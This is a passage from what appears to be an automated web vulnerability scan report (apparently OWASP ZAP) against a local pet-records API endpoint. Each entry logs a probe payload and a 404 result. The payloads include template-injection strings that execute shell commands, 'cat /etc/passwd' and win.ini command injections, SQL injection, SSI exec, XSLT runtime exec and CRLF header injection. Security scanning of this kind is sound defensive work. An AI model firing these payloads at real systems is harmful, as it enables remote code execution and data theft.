  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("5;URL='https://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("5;URL='https://8225419074784479462.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("KPaZkJAFZTMbqMKTBAkwKdVKLjlokQHtTLqlSAlbXOceoXwYwhQsWwkhjISuCxPmdPDkljeGsEvNJEtEfoCDIekMXXEiXlgrChNZhLESMBRHnRuwoWmwGQDvlAOoLfhiWKBUPIvWCoISwJfNWOTHFFgnxbbumoeHAWWVxTynZKBHaLoAArsCyOiXsSZbSFnPMlsXBHcTAXtrsvxCxlfPkRGijndxaXaIJreQOEwGPyiCZXTEHoEICmMXFoXGweMTSdDMoaCJApiwnUjjmtUJyRQjeRYyKdKawWgqqVSTWlAMhLIpdKpLYKQKRhBcwAKYOdlQyZwoFBxDaukBbwZAcMCGJcGuvkHSFSTOmaBkknVxIuiNGEMKnxqEQeFGOYIDXtLdvMxRtFOMXLhpTRKkZGmJOOGHFyowvMRpuoWVsiHoGwxqYDRLRBkoaGLTVVkSnnfCrwhfdenEeyuljfeQObCKuwECrRnRrLZQQneiFSJDQgjrpwhVhRuUMrCgEsx)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("Set-cookie: Tamper=e4cc31f7-64cb-47ac-bf8e-f2b1085ec441")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("URL='http://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("\"+response.write(804,116*49,346)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("any?\nSet-cookie: Tamper=e4cc31f7-64cb-47ac-bf8e-f2b1085ec441")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("any?\r\nSet-cookie: Tamper=e4cc31f7-64cb-47ac-bf8e-f2b1085ec441")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("any?\r\nSet-cookie: Tamper=e4cc31f7-64cb-47ac-bf8e-f2b1085ec441\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("any\nSet-cookie: Tamper=e4cc31f7-64cb-47ac-bf8e-f2b1085ec441")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("any\r\nSet-cookie: Tamper=e4cc31f7-64cb-47ac-bf8e-f2b1085ec441")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("any\r\nSet-cookie: Tamper=e4cc31f7-64cb-47ac-bf8e-f2b1085ec441\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("http://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("https://8225419074784479462%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("https://8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("https://8225419074784479462.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("https://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("response.write(804,116*49,346)")`
  * Method: `POST`
  * Parameter: ``
